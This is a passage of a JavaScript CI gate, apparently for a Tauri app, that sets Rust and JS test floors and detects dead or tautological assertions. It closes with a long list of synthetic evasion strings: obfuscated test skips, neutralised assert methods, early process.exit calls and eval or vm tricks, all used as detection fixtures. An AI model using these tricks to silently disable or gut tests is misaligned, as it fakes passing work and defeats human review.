              inner[1].replace(/\s+/g, ' ') + ')) carrying ' +
              'test — false in every actual CI environment');
          }
        }
      };
      judgeCfgAttr(cfgAttr[1], [], '');
    }
    if (/^cfg_attr\s*\(/.test(body) &&
        (/\bfeature\s*=/.test(body) ||
         cfgAlwaysFalse(body.replace(/\s+/g, '')
           .replace(/^cfg_attr\(/, '').replace(/,[^,]*\)$/, ''))) &&
        /\b(?:test|ignore)\b/.test(body)) {
      problems.push(name + ' contains cfg_attr(never, ' +
        'test/ignore) — a test compiled out by cfg');
    }
  }
  return problems;
}

// Round-14 متوسط CI 8: per-file Rust #[test] floors.
// There was no floor at all: deleting Rust tests (or
// cfg-ing out a whole mod tests) shrank the suite green.
// Floors sit just under the round-14 counts (lib 103,
// cache 62, aladhan 22, desktop 21, main 0) so wholesale
// deletion fails while adding tests stays free; a new
// Rust file lands with its floor, like the JS table.
const RUST_TEST_FLOORS = {
  'src-tauri/src/lib.rs': 95,
  'src-tauri/src/cache.rs': 57,
  'src-tauri/src/aladhan.rs': 20,
  'src-tauri/src/desktop.rs': 19,
  'src-tauri/src/main.rs': 0,
  'src-tauri/src/selftest.rs': 2,
  'src-tauri/build.rs': 0
};

function rustTestCount(source) {
  const code = stripRustNonCode(source);
  return (code.match(
    /#\[\s*(?:[A-Za-z_][A-Za-z0-9_]*::)*test\s*\]/g) || [])
    .length;
}

function rustFloorProblems(files) {
  // files: Map relPath -> source
  const problems = [];
  for (const [file, source] of files) {
    const floor = RUST_TEST_FLOORS[file];
    if (floor === undefined) {
      problems.push(file + ' has no reviewed Rust test ' +
        'floor — add it to RUST_TEST_FLOORS in the same ' +
        'change that adds the file');
      continue;
    }
    const count = rustTestCount(source);
    if (count < floor) {
      problems.push(file + ' declares ' + count +
        ' #[test] functions, below the reviewed floor ' +
        'of ' + floor + ' — deleting Rust tests is a ' +
        'silent suite shrink');
    }
  }
  for (const file of Object.keys(RUST_TEST_FLOORS)) {
    if (!files.has(file)) {
      problems.push(file + ' is missing — the reviewed ' +
        'Rust test inventory drifted');
    }
  }
  return problems;
}

// Assertion accounting for the floors (round-13 متوسط
// CI 6): count MEANINGFUL assertions and ban tautologies
// outright. Replacing real assertions with assert.ok(true)
// kept the old count and passed; now a tautology counts
// for nothing and fails by name. A tautology is an
// assert.ok/assert of a lone literal (true, a number, a
// blanked string literal, !false, true && true kin) or
// an equality assertion of a value with itself / of two
// literals. assert.fail(…) is meaningful: it can fail.
function assertStats(source) {
  const code = stripJsNonCode(source);
  const literal = /^(?:true|false|null|undefined|NaN|Infinity|-?\d+(?:\.\d+)?|)$/;
  // Round-14 بسيط CI + round-15 بسيط CI: dead-code
  // assertions count for nothing and are named as
  // tautologies, so floors cannot be stuffed with
  // assertions that never run. Ranges that can never
  // execute, by a deliberately narrow static analysis
  // over stripped code (strings/comments/regexes
  // blanked): constant-false if/while/for branches and
  // constant-true else branches (false, !true, 1===2
  // and kin), short-circuit right sides (false && …,
  // true || …), statements after an unconditional
  // return/throw/break/continue in the same block
  // (reset at a switch case/default label, named
  // function bodies excluded — declarations hoist),
  // and helper functions with no live reference outside
  // their own body, iterated to a fixpoint so a helper
  // called only from dead code (or only from another
  // dead helper) is dead too. Documented bound: no
  // variable-constant propagation (const F = false;
  // if (F) …), no ternary branches, unbraced nested
  // control statements approximate to the first
  // top-level semicolon/block, and a key arriving from
  // another module is outside this scan.
  const deadRanges = [];
  const braceRange = (openIdx) => {
    let depth = 0;
    for (let i = openIdx; i < code.length; i++) {
      if (code[i] === '{') depth++;
      else if (code[i] === '}') {
        depth--;
        if (depth === 0) return [openIdx, i];
      }
    }
    return [openIdx, code.length];
  };
  const inDead = (idx) => deadRanges.some(
    ([a, b]) => idx >= a && idx <= b);
  // Constant-fold a condition: true, false, or null
  // (unknown). Literals, !, &&, ||, and comparisons of
  // numeric/boolean literals only.
  const constExpr = (text) => {
    let expr = text.trim();
    if (expr.startsWith('(') && expr.endsWith(')')) {
      let depth = 0;
      let wraps = true;
      for (let i = 0; i < expr.length; i++) {
        if (expr[i] === '(') depth++;
        else if (expr[i] === ')') {
          depth--;
          if (depth === 0 && i < expr.length - 1) wraps = false;
        }
      }
      if (wraps) return constExpr(expr.slice(1, -1));
    }
    const splitTop = (op) => {
      const parts = [];
      let depth = 0;
      let start = 0;
      for (let i = 0; i < expr.length; i++) {
        if ('([{'.includes(expr[i])) depth++;
        else if (')]}'.includes(expr[i])) depth--;
        else if (depth === 0 && expr.startsWith(op, i)) {
          parts.push(expr.slice(start, i));
          start = i + op.length;
          i += op.length - 1;
        }
      }
      parts.push(expr.slice(start));
      return parts;
    };
    const orParts = splitTop('||');
    if (orParts.length > 1) {
      const values = orParts.map(constExpr);
      if (values.some((v) => v === true)) return true;
      if (values.every((v) => v === false)) return false;
      return null;
    }
    const andParts = splitTop('&&');
    if (andParts.length > 1) {
      const values = andParts.map(constExpr);
      if (values.some((v) => v === false)) return false;
      if (values.every((v) => v === true)) return true;
      return null;
    }
    if (expr.startsWith('!') && !expr.startsWith('!=')) {
      const inner = constExpr(expr.slice(1));
      return inner === null ? null : !inner;
    }
    const cmp = /^(-?\d+(?:\.\d+)?|true|false|null|undefined)\s*(===|!==|==|!=|<=|>=|<|>)\s*(-?\d+(?:\.\d+)?|true|false|null|undefined)$/
      .exec(expr);
    if (cmp) {
      const val = (x) => x === 'true' ? true
        : x === 'false' ? false
        : x === 'null' ? null
        : x === 'undefined' ? undefined : Number(x);
      const a = val(cmp[1]);
      const b = val(cmp[3]);
      if (cmp[2] === '===') return a === b;
      if (cmp[2] === '!==') return a !== b;
      if (cmp[2] === '==') return a == b; // eslint-disable-line eqeqeq
      if (cmp[2] === '!=') return a != b; // eslint-disable-line eqeqeq
      if (cmp[2] === '<=') return a <= b;
      if (cmp[2] === '>=') return a >= b;
      if (cmp[2] === '<') return a < b;
      return a > b;
    }
    if (expr === 'true' || expr === 'Infinity') return true;
    if (['false', 'null', 'undefined', 'NaN'].includes(expr)) {
      return false;
    }
    if (/^-?\d+(?:\.\d+)?$/.test(expr)) return Number(expr) !== 0;
    return null;
  };
  // Extent of the statement starting at idx (after
  // leading whitespace): a brace block, or up to the
  // first top-level semicolon, continuing over
  // else/catch/finally after a block.
  const statementRange = (idx) => {
    let i = idx;
    while (i < code.length && /\s/.test(code[i])) i++;
    const start = i;
    if (code[i] === '{') return braceRange(i);
    let depth = 0;
    while (i < code.length) {
      const c = code[i];
      if ('([{'.includes(c)) {
        if (c === '{' && depth === 0) {
          const [, close] = braceRange(i);
          i = close + 1;
          const rest = code.slice(i);
          const cont = /^\s*(?:else|catch|finally)\b/.exec(rest);
          if (!cont) return [start, close];
          i += cont[0].length;
          continue;
        }
        depth++;
      } else if (')]}'.includes(c)) {
        if (depth === 0) return [start, i - 1];
        depth--;
      } else if (c === ';' && depth === 0) {
        return [start, i];
      }
      i++;
    }
    return [start, code.length];
  };
  const parenText = (openIdx) => {
    let depth = 0;
    for (let i = openIdx; i < code.length; i++) {
      if (code[i] === '(') depth++;
      else if (code[i] === ')') {
        depth--;
        if (depth === 0) {
          return { text: code.slice(openIdx + 1, i), end: i };
        }
      }
    }
    return { text: code.slice(openIdx + 1), end: code.length };
  };
  for (const m of code.matchAll(/\b(if|while|for)\s*\(/g)) {
    const open = m.index + m[0].length - 1;
    const { text, end } = parenText(open);
    let condText = text;
    if (m[1] === 'for') {
      const parts = [];
      let depth = 0;
      let start = 0;
      for (let i = 0; i < text.length; i++) {
        if ('([{'.includes(text[i])) depth++;
        else if (')]}'.includes(text[i])) depth--;
        else if (text[i] === ';' && depth === 0) {
          parts.push(text.slice(start, i));
          start = i + 1;
        }
      }
      parts.push(text.slice(start));
      condText = parts.length > 1 ? parts[1] : '';
      if (condText.trim() === '') continue;
    }
    const cond = constExpr(condText);
    if (cond === null) continue;
    const body = statementRange(end + 1);
    if (cond === false) {
      deadRanges.push(body);
    } else if (m[1] === 'if') {
      const rest = code.slice(body[1] + 1);
      const elseAt = /^\s*else\b/.exec(rest);
      if (elseAt) {
        deadRanges.push(statementRange(
          body[1] + 1 + elseAt[0].length));
      }
    }
  }
  // Short-circuit right sides: false && …, true || …,
  // parenthesized/comparison constant left sides. The
  // left side must start at an expression boundary, so
  // x === false && assert… (live) is not flagged.
  const rhsRange = (idx, stopAtOr) => {
    let depth = 0;
    let i = idx;
    while (i < code.length) {
      const c = code[i];
      if ('([{'.includes(c)) depth++;
      else if (')]}'.includes(c)) {
        if (depth === 0) return [idx, i - 1];
        depth--;
      } else if (depth === 0 &&
          (c === ';' || c === ',' || c === '?')) {
        return [idx, i - 1];
      } else if (depth === 0 && stopAtOr &&
          code.startsWith('||', i)) {
        return [idx, i - 1];
      }
      i++;
    }
    return [idx, code.length];
  };
  const prevText = (idx) => {
    let end = idx;
    while (end > 0 && /\s/.test(code[end - 1])) end--;
    return code.slice(Math.max(0, end - 60), end);
  };
  const atBoundary = (idx) => {
    const before = prevText(idx);
    if (before === '') return true;
    if (/(?:===|!==|==|!=|<=|>=)$/.test(before)) return false;
    const last = before[before.length - 1];
    if ('(,;{}[?:=!&|+-*/%<>^~'.includes(last)) return true;
    return /\b(?:return|case|typeof|void|delete|in|of|instanceof)$/
      .test(before);
  };
  for (const m of code.matchAll(
      /(!*\s*(?:false|true|null|undefined|0|1))\s*(&&|\|\|)/g)) {
    const lhs = constExpr(m[1].replace(/\s+/g, ''));
    if (lhs === null) continue;
    if ((m[2] === '&&') !== (lhs === false)) continue;
    if (!atBoundary(m.index)) continue;
    deadRanges.push(rhsRange(
      m.index + m[0].length, m[2] === '&&'));
  }
  for (const m of code.matchAll(/\(([^()]*)\)\s*(&&|\|\|)/g)) {
    const lhs = constExpr(m[1]);
    if (lhs === null) continue;
    if ((m[2] === '&&') !== (lhs === false)) continue;
    if (!atBoundary(m.index)) continue;
    deadRanges.push(rhsRange(
      m.index + m[0].length, m[2] === '&&'));
  }
  for (const m of code.matchAll(
      /(-?\d+(?:\.\d+)?\s*(?:===|!==|==|!=|<=|>=|<|>)\s*-?\d+(?:\.\d+)?)\s*(&&|\|\|)/g)) {
    const lhs = constExpr(m[1]);
    if (lhs === null) continue;
    if ((m[2] === '&&') !== (lhs === false)) continue;
    if (!atBoundary(m.index)) continue;
    deadRanges.push(rhsRange(
      m.index + m[0].length, m[2] === '&&'));
  }
  // After an unconditional jump in a block.
  const blocks = [];
  {
    const stack = [];
    for (let i = 0; i < code.length; i++) {
      if (code[i] === '{') stack.push(i);
      else if (code[i] === '}' && stack.length > 0) {
        blocks.push([stack.pop(), i]);
      }
    }
  }
  const functionBodies = [];
  for (const m of code.matchAll(
      /\bfunction\s*(?:[A-Za-z_$][\w$]*)?\s*\([^)]*\)\s*\{/g)) {
    functionBodies.push(
      braceRange(m.index + m[0].length - 1));
  }
  for (const m of code.matchAll(
      /\b(return|throw|break|continue)\b/g)) {
    const before = prevText(m.index);
    if (/\b(?:else|do)$/.test(before)) continue;
    if (before.endsWith(')')) {
      // if (…) return; / while (…) break; — conditional
      // single statement, following code is live.
      let depth = 0;
      let open = -1;
      for (let i = m.index - 1; i >= 0; i--) {
        if (code[i] === ')') depth++;
        else if (code[i] === '(') {
          depth--;
          if (depth === 0) { open = i; break; }
        }
      }
      if (open !== -1 &&
          /\b(?:if|while|for|with)$/.test(prevText(open))) {
        continue;
      }
    }
    if (before.endsWith('.')) continue;
    const enclosing = blocks
      .filter(([a, b]) => m.index > a && m.index < b)
      .sort((x, y) => (x[1] - x[0]) - (y[1] - y[0]))[0];
    const blockClose = enclosing ? enclosing[1] : code.length;
    const [, stmtEnd] = statementRange(m.index);
    let deadEnd = blockClose;
    // A switch label at the same depth revives the rest
    // (only a switch block has labels to revive it).
    const isSwitch = enclosing &&
      /\bswitch\s*\([^)]*\)\s*$/.test(
        code.slice(Math.max(0, enclosing[0] - 80),
          enclosing[0]));
    let relDepth = 0;
    if (!isSwitch) relDepth = -1;
    for (let i = stmtEnd + 1;
        isSwitch && i < blockClose; i++) {
      if (code[i] === '{') relDepth++;
      else if (code[i] === '}') relDepth--;
      else if (relDepth === 0 &&
          /^(?:case\b[^:;{}]*|default)\s*:/.test(
            code.slice(i, i + 80)) &&
          !/[\w$]/.test(code[i - 1] || '')) {
        deadEnd = i - 1;
        break;
      }
    }
    if (stmtEnd + 1 > deadEnd) continue;
    // Named/anonymous function bodies inside the dead
    // span stay live (declarations hoist); the spans
    // between them are dead.
    let cursor = stmtEnd + 1;
    const inner = functionBodies
      .filter(([a, b]) => a >= cursor && b <= deadEnd)
      .sort((x, y) => x[0] - y[0]);
    for (const [a, b] of inner) {
      if (a > cursor) deadRanges.push([cursor, a - 1]);
      cursor = Math.max(cursor, b + 1);
    }
    if (cursor <= deadEnd) deadRanges.push([cursor, deadEnd]);
  }
  const helperRe = new RegExp(
    '(?:function\\s+([A-Za-z_$][\\w$]*)\\s*\\([^)]*\\)|' +
    '(?:const|let|var)\\s+([A-Za-z_$][\\w$]*)\\s*=\\s*' +
    '(?:async\\s*)?(?:\\([^)]*\\)|[A-Za-z_$][\\w$]*)' +
    '\\s*=>)\\s*\\{', 'g');
  const helpers = [];
  for (const m of code.matchAll(helperRe)) {
    const helperName = m[1] || m[2];
    if (helperName === 'test') continue;
    const openIdx = m.index + m[0].length - 1;
    helpers.push({
      name: helperName,
      decl: m.index,
      range: braceRange(openIdx),
      dead: false
    });
  }
  for (const helper of helpers) {
    const refRe = new RegExp(
      '\\b' + helper.name.replace(/\$/g, '\\$') + '\\b', 'g');
    helper.refs = [...code.matchAll(refRe)]
      .map((ref) => ref.index)
      .filter((idx) => idx < helper.decl ||
        idx > helper.range[1]);
  }
  let changed = true;
  while (changed) {
    changed = false;
    for (const helper of helpers) {
      if (helper.dead) continue;
      if (!helper.refs.some((idx) => !inDead(idx))) {
        helper.dead = true;
        deadRanges.push(helper.range);
        changed = true;
      }
    }
  }
  let total = 0;
  let tautologies = 0;
  for (const m of code.matchAll(
      /\bassert\s*(?:\.\s*([A-Za-z]+))?\s*\(/g)) {
    total++;
    const method = m[1] || 'ok';
    if (inDead(m.index)) { tautologies++; continue; }
    if (method === 'fail') continue;
    // Argument list text, balanced-paren extracted from
    // stripped code (strings/regexes already blanked).
    const open = m.index + m[0].length - 1;
    let depth = 0;
    let end = code.length;
    for (let i = open; i < code.length; i++) {
      if (code[i] === '(') depth++;
      else if (code[i] === ')') {
        depth--;
        if (depth === 0) { end = i; break; }
      }
    }
    const argsText = code.slice(open + 1, end);
    const args = [];
    let argDepth = 0;
    let start = 0;
    for (let i = 0; i < argsText.length; i++) {
      const c = argsText[i];
      if (c === '(' || c === '[' || c === '{') argDepth++;
      else if (c === ')' || c === ']' || c === '}') argDepth--;
      else if (c === ',' && argDepth === 0) {
        args.push(argsText.slice(start, i).trim());
        start = i + 1;
      }
    }
    args.push(argsText.slice(start).trim());
    const first = args[0] || '';
    // Round-14 بسيط CI: assert.ok(x === x) and kin, and
    // dead-code assertions, are tautologies too.
    const selfEqual =
      /\b([A-Za-z_$][\w$]*(?:\.[A-Za-z_$][\w$]*)*)\s*===?\s*\1\b/
        .test(first) ||
      /^(?:true|false|-?\d+(?:\.\d+)?)\s*===?\s*(?:true|false|-?\d+(?:\.\d+)?)$/
        .test(first);
    if (inDead(m.index)) {
      tautologies++;
    } else if (method === 'ok' &&
        (literal.test(first) || selfEqual ||
         /^!+\s*(?:true|false)$/.test(first) ||
         /^(?:true|false)\s*(?:&&|\|\|)\s*(?:true|false)$/
           .test(first) ||
         /\btrue\s*\|\|/.test(first) ||
         /\|\|\s*true\b/.test(first))) {
      tautologies++;
    } else if (['equal', 'strictEqual', 'deepEqual',
        'deepStrictEqual'].includes(method) &&
        args.length >= 2 &&
        ((first !== '' && first === args[1]) ||
         (literal.test(first) && literal.test(args[1])))) {
      tautologies++;
    }
  }
  // Test declarations only: foo.test( (a regex test call)
  // used to inflate the count. Declarations sit at line
  // start or after ; { } in this suite's style.
  const testIdx = new Set();
  for (const m of code.matchAll(
      /(?:^|\n)\s*test\s*\(|[;{}]\s*test\s*\(/g)) {
    testIdx.add(m.index);
  }
  const tests = testIdx.size;
  return { total, tautologies, meaningful: total - tautologies,
    tests };
}

// Per-file floors: 90% of the meaningful-assertion/test
// counts at the round-14 review (ASSERT_FLOORS, generated
// from stripped code). Round-14 بسيط CI: the round-13
// half-height floors let half a file's assertions be
// deleted green; at 90% only a small consolidation
// passes, and test declarations are counted exactly
// (foo.test( no longer inflates them). Round-13 متوسط
// CI 6: the table now covers EVERY test file, round12-ci
// and round12-js themselves included, and a file with no
// floor fails instead of falling back to a token default
// (gutting round12-ci to a stub used to pass on it) —
// adding a test file lands with its floor, like the
// inventory entry.
function floorProblems(name, source) {
  const stats = assertStats(source);
  const problems = [];
  const floor = ASSERT_FLOORS[name];
  if (!floor) {
    problems.push(name + ' has no reviewed assertion ' +
      'floor — add it to ASSERT_FLOORS in the same change ' +
      'that adds the file; a default floor lets a gutted ' +
      'file pass green');
  } else {
    if (stats.meaningful < floor.asserts) {
      problems.push(name + ' has ' + stats.meaningful +
        ' meaningful assertions, below the reviewed floor ' +
        'of ' + floor.asserts + ' — deleting assertions ' +
        'while keeping test( is a silent suite shrink');
    }
    if (stats.tests < floor.tests) {
      problems.push(name + ' declares ' + stats.tests +
        ' tests, below the reviewed floor of ' + floor.tests);
    }
  }
  if (stats.tautologies > 0) {
    problems.push(name + ' contains ' + stats.tautologies +
      ' tautological/dead-code assertion(s) ' +
      '(assert.ok(true), assert.ok(x === x), if(false) ' +
      'and uncalled-helper kin) — ' +
      'they assert nothing and do not count toward the ' +
      'floor; assert something that can fail');
  }
  return problems;
}


test('no disabled tests or gutted assertions (CI 4)', () => {
  const problems = [];
  for (const name of fs.readdirSync(path.join(root, 'tests'))
      .filter((n) => n.endsWith('.test.js')).sort()) {
    const source = read('tests/' + name);
    problems.push(...jsDisableProblems(name, source));
    problems.push(...floorProblems(name, source));
  }
  const rustFiles = treeFiles().filter((f) =>
    f.startsWith('src-tauri/') && f.endsWith('.rs'));
  assert.ok(rustFiles.length >= 5,
    'suspiciously few Rust files scanned: ' + rustFiles);
  const rustSources = new Map();
  for (const file of rustFiles) {
    const source = read(file);
    rustSources.set(file, source);
    problems.push(...rustDisableProblems(file, source));
  }
  problems.push(...rustFloorProblems(rustSources));
  assert.deepEqual(problems, [],
    'test-disabling surface drifted');
});

test('disable gate catches each spelling, spares prose (synthetic)', () => {
  const clean = "const test = require('node:test');\n" +
    "test('x', () => { assert.ok(true); });\n";
  assert.deepEqual(jsDisableProblems('x.test.js', clean), [],
    'plain test must pass');
  for (const bad of [
    "test.skip('x', () => {});",
    "test.todo('x');",
    "test.only('x', () => {});",
    "it.skip('x', () => {});",
    "describe.skip('x', () => {});",
    "test('x', { skip: true }, () => {});",
    "test('x', (t) => { t.todo(); });",
    "test('x', (t) => { t.skip('later'); });",
    // The reviewed spelling without its CI guard.
    "test('x', (t) => { " + ALLOWED_BASH_SKIP + '; });',
    // Round-13 متوسط CI 7 equivalents.
    "test['skip']('x', () => {});",
    'test["only"](\'x\', () => {});',
    "it[`todo`]('x');",
    "test?.skip('x', () => {});",
    "const s = test.skip; s('x', () => {});",
    "let s; s = it.todo; s('x');",
    "const s = test['skip']; s('x', () => {});",
    "const { skip } = test; skip('x', () => {});",
    "const { skip: s } = test; s('x', () => {});",
    "const tt = test; tt.skip('x', () => {});",
    "const { test: tt } = require('node:test');",
    "test('x', { ['skip']: true }, () => {});",
    'test(\'x\', { ["todo"]: true }, () => {});',
    "test('x', { 'skip': true }, () => {});",
    "test('x', { timeout: 1, skip: true }, () => {});",
    "const skip = true; test('x', { skip }, () => {});",
    "const k = 'skip'; test[k]('x', () => {});",
    "test('x', (t) => { t['skip']('later'); });",
    // Round-14 متوسط CI 8 equivalents.
    "test('x', (ctx) => { ctx.skip(); });",
    "test('x', (context) => { context.todo(); });",
    "const o = {}; o.skip = true; test('x', o, () => {});",
    "const o = {}; o.only = true; test('x', o, () => {});",
    "test('x', { ['sk' + 'ip']: true }, () => {});",
    "const o = {}; o['sk' + 'ip'] = true; test('x', o, () => {});",
    "test('x', (ctx) => { ctx['skip'](); });",
    "Reflect.get(test, 'skip')('x', () => {});",
    "const s = Reflect.get(test, 'sk' + 'ip'); s('x', () => {});",
    "const tt = require('node:test').test; tt.skip('x', () => {});",
    "const nt = require('node:test'); nt.skip('x', () => {});",
    "const { test: tt } = require('node:test'); tt('x', () => {});",
    "Object.defineProperty(o, 'skip', { value: true });",
    "Object.assign(o, { skip: true }); test('x', o, () => {});",
    "import tt from 'node:test'; tt.skip('x', () => {});",
    // Round-15 متوسط CI 6 equivalents.
    "test('x', (ctx) => { ctx.sk\\u0069p(); });",
    "test.sk\\u0069p('x', () => {});",
    "test('x', { sk\\u0069p: true }, () => {});",
    "const k = 'skip'; const o = {}; o[k] = true; " +
      "test('x', o, () => {});",
    "const k = 'sk' + 'ip'; const o = {}; o[k] = true;",
    "test('x', (ctx) => { const k = 'skip'; ctx[k](); });",
    "test('x', (ctx) => { ctx[k](); });",
    "const o = {}; o['sk\\x69p'] = true; test('x', o, () => {});",
    "const o = JSON.parse('{\"skip\":true}'); " +
      "test('x', o, () => {});",
    "const s = '{\"skip\":true}'; const o = JSON.parse(s);",
    "Object.defineProperty(o, 'sk' + 'ip', { value: true });",
    "Object.defineProperty(o, k, { value: true });",
    "const o = {}; o[String.fromCharCode(115, 107, 105, 112)] = true;",
    "const k = String.fromCharCode(115, 107, 105, 112); " +
      "const o = {}; o[k] = true;",
    "assert.ok = () => {}; assert.equal = () => {};",
    "assert['ok'] = () => {};",
    "const a = assert; a.ok = () => {};",
    "process.exit(0);",
    "process['exit'](0);",
    "process.exitCode = 0;",
    // Round-16 متوسط CI 1-7 equivalents.
    // Identity escapes / line continuation in the key.
    "const o = {}; o['\\skip'] = true; test('x', o, () => {});",
    "test('x', { 's\\kip': true }, () => {});",
    "test('x', { 'sk\\\nip': true }, () => {});",
    "const k = '\\skip'; const o = {}; o[k] = true;",
    // Getter / method options, spread included.
    "test('x', { get skip() { return true; } }, () => {});",
    "test('x', { get todo() { return true; } }, () => {});",
    "test('x', { ...{ get skip() { return true; } } }, () => {});",
    "test('x', { get 'skip'() { return true; } }, () => {});",
    "test('x', { skip() { return true; } }, () => {});",
    // Fake assert / unpinned assert import.
    "const assert = { ok() {}, equal() {} }; assert.ok(false);",
    "let assert = require('node:assert/strict');",
    "const assert = require('assert');",
    "const a = require('node:assert/strict'); a.ok(false);",
    "function assert() {} assert.ok(false);",
    "const { strict: assert } = require('node:assert');",
    "const f = (assert) => assert.ok(true); f({ ok() {} });",
    // Indirect assert neutralization, transitive aliases.
    "const a = assert; const b = a; b.ok = () => {};",
    "(assert).ok = () => {};",
    "[assert][0].ok = () => {};",
    "require('node:assert/strict').ok = () => {};",
    "const a = require('node:assert/strict'); " +
      "const b = a; b.ok = () => {};",
    "assert.strict.ok = () => {};",
    // process.exit/kill/abort by alias/destructuring.
    "const p = process; p.exit(0);",
    "const { exit } = process; exit(0);",
    "const { exit: e } = require('node:process'); e(0);",
    "(process).exit(0);",
    "process.kill(process.pid, 'SIGTERM');",
    "process.abort();",
    "const p = process; const q = p; q.kill(1);",
    "const e = process.exit; e(0);",
    "const { kill: k } = process; k(1);",
    "require('node:process').exit(0);",
    "const p = process; p['exit'](0);",
    // eval/Function/vm evaluators.
    "eval('t.skip()');",
    "new Function('t', 't.skip()')(t);",
    "const F = Function; F('x')();",
    "require('node:vm').runInThisContext('x');",
    "const vm = require('node:vm'); vm.runInThisContext('x');",
    "const v = require('node:vm'); v.runInContext('x', {});",
    // Parenthesized/template computed keys.
    "const o = {}; o[('skip')] = true; test('x', o, () => {});",
    "const o = {}; o[('sk' + 'ip')] = true;",
    "test('x', { [('skip')]: true }, () => {});",
    "const o = {}; o[`sk${'ip'}`] = true; test('x', o, () => {});",
    // Destructuring-bound key.
    "const { x: k } = { x: 'skip' }; const o = {}; o[k] = true;",
    "const [k] = ['skip']; const o = {}; o[k] = true;",
    // Decoders: Buffer.from base64, fromCharCode alias.
    "const o = {}; " +
      "o[Buffer.from('c2tpcA==', 'base64').toString()] = true;",
    "const k = Buffer.from('c2tpcA==', 'base64').toString(); " +
      "const o = {}; o[k] = true;",
    "const f = String.fromCharCode; const o = {}; " +
      "o[f(115, 107, 105, 112)] = true;",
    "const { fromCharCode: f } = String; const o = {}; " +
      "o[f(115, 107, 105, 112)] = true;",
    // __defineGetter__ option.
    "const o = {}; o.__defineGetter__('skip', () => true); " +
      "test('x', o, () => {});",
    // Round-17 متوسط CI 1: .constructor evaluators.
    "const F = (() => {}).constructor; " +
      "F('t', 't.skip()')(test);",
    "const F = (async () => {}).constructor; F('x')();",
    "const F = ({}).constructor.constructor; F('x')();",
    "const F = (() => {})['constructor']; F('x')();",
    "const F = (() => {})['constr' + 'uctor']; F('x')();",
    "const F = (() => {})[`construc${'tor'}`]; F('x')();",
    "const { constructor: F } = () => {}; F('x')();",
    "const k = 'constructor'; const F = (() => {})[k];",
    // Template/bound keys spelling eval/Function.
    "globalThis[`ev${'al'}`]('process.exit(0)');",
    "globalThis[`Func${'tion'}`]('x')();",
    "const k = `ev${'al'}`; globalThis[k]('x');",
    "const k = 'eval'; globalThis[k]('x');",
    // require read composite in every module pin.
    "const v = require('node:' + 'vm'); " +
      "v.runInContext('x', {});",
    "const tt = require('node:' + 'test'); tt.skip('x');",
    "const m = 'node:vm'; const v = require(m);",
    // Round-17 متوسط CI 2: literal containers holding
    // assert/process, every named form and kin.
    "const o = { a: assert }; o.a.ok = function() {};",
    "const { a } = { a: assert }; a.ok = function() {};",
    "const arr = [assert]; arr[0].ok = function() {};",
    "const o = { assert }; o.assert.ok = function() {};",
    "const { assert: a } = { assert }; a.ok = () => {};",
    "const o = { a: { b: assert } }; o.a.b.ok = () => {};",
    "const o = { a: assert }; const a = o.a; a.ok = () => {};",
    "const o = { a: assert }; const { a } = o; a.ok = () => {};",
    "const arr = [assert]; const [a] = arr; a.ok = () => {};",
    "const o = {}; o.a = assert; o.a.ok = () => {};",
    "const o = { a: assert }; o['a'].ok = () => {};",
    "const o = { a: assert }; delete o.a.ok;",
    "const o = { a: assert }; " +
      "Object.assign(o.a, { ok() {} });",
    "const o = { get a() { return assert; } }; " +
      "o.a.ok = () => {};",
    "const o = { ...{ a: assert } }; o.a.ok = () => {};",
    "const arr = [...[assert]]; arr[0].ok = () => {};",
    "const o = { a: assert }; const o2 = o; o2.a.ok = () => {};",
    "const o = { p: process }; o.p.exitCode = 0;",
    "const assert = require('node:' + 'assert/strict');",
    "const o = { p: process }; o.p.exit(0);",
    "const { p } = { p: process }; p.exit(0);",
    "const arr = [process]; arr[0].exit(0);",
    "const o = { process }; o.process.kill(1);",
    "const o = { p: process }; const p = o.p; p.abort();",
    // require composite for assert/process.
    "const a = require('node:' + 'assert/strict'); " +
      "a.ok = function() {};",
    "const p = require('node:' + 'process'); p.exit(0);",
    "require('node:' + 'assert/strict').ok = () => {};",
    "require('node:' + 'process').exit(0);",
    "const o = { a: require('node:' + 'assert') }; " +
      "o.a.ok = () => {};",
    // Template/concat process exit keys.
    "process[`ex${'it'}`](0);",
    "process[`ki${'ll'}`](1);",
    "process[`ab${'ort'}`]();",
    "process['ex' + 'it'](0);",
    "const { ['ex' + 'it']: e } = process; e(0);",
    // mock.method neutralizing assert/process.
    "test.mock.method(assert, 'ok', function() {});",
    "test.mock.method(process, 'exit', function() {});",
    "test['mock'].method(assert, 'ok', function() {});",
    "test[`mo${'ck'}`].method(assert, 'ok', () => {});",
    // Round-17 متوسط CI 3: brace inside the template
    // interpolation (string, nested template, comment,
    // regex) must not cut the static parts.
    "const o = {}; o[`sk${'}' && ''}ip`] = true; " +
      "test('x', o, () => {});",
    "const o = {}; o[`sk${`}` && ''}ip`] = true;",
    "const o = {}; o[`sk${/* } */''}ip`] = true;",
    "const o = {}; o[`sk${/}/.test('}') && ''}ip`] = true;",
    // Round-20 متوسط: optional-member / bracket Object /
    // optional-require disabling spellings (each executed
    // in node by the round-20 gates front).
    "process?.exit(0);",
    "process?.kill(1);",
    "process?.abort();",
    "const p = process; p?.exit(0);",
    "const o = { p: process }; o.p?.exit(0);",
    "const o = { p: process }; o.p?.kill(1);",
    "const e = process?.exit; e(0);",
    "require('node:process')?.exit(0);",
    "process?.exitCode = 0;",
    "Object['assign'](assert, { ok() {} });",
    "Object?.assign(assert, { ok() {} });",
    "Object['defineProperty'](opts, 'skip', " +
      "{ value: true });",
    "Object?.defineProperty(opts, 'skip', " +
      "{ value: true });",
    "Object?.defineProperty(assert, 'ok', " +
      "{ value: () => {} });",
    "Object['defineProperties'](assert, " +
      "{ ok: { value: () => {} } });",
    "const k = 'assign'; Object[k](assert, { ok() {} });",
    "require?.('node:assert').ok = () => {};",
    "require?.('node:assert/strict').ok = () => {};",
    "const a = require?.('node:assert'); a.ok = () => {};",
    // Round-21 متوسط: adjacent spellings of the
    // round-20 fixes (each executed in node by the
    // round-21 gates front).
    "Object.assign?.(assert, { ok() {} });",
    "Object?.assign?.(assert, { ok() {} });",
    "(Object).assign(assert, { ok() {} });",
    "((Object)).assign(assert, { ok() {} });",
    "(Object.assign)(assert, { ok() {} });",
    "Object.assign.call(Object, assert, { ok() {} });",
    "Object.assign?.call(Object, assert, { ok() {} });",
    "Object?.assign.call(Object, assert, { ok() {} });",
    "Object.assign.apply(Object, [assert, { ok() {} }]);",
    "Object.assign.bind(Object, assert, { ok() {} })();",
    "Object.assign.bind(Object)(assert, { ok() {} });",
    "Object.defineProperty?.(assert, 'ok', " +
      "{ value: function() {} });",
    "(Object).defineProperty(assert, 'ok', " +
      "{ value: function() {} });",
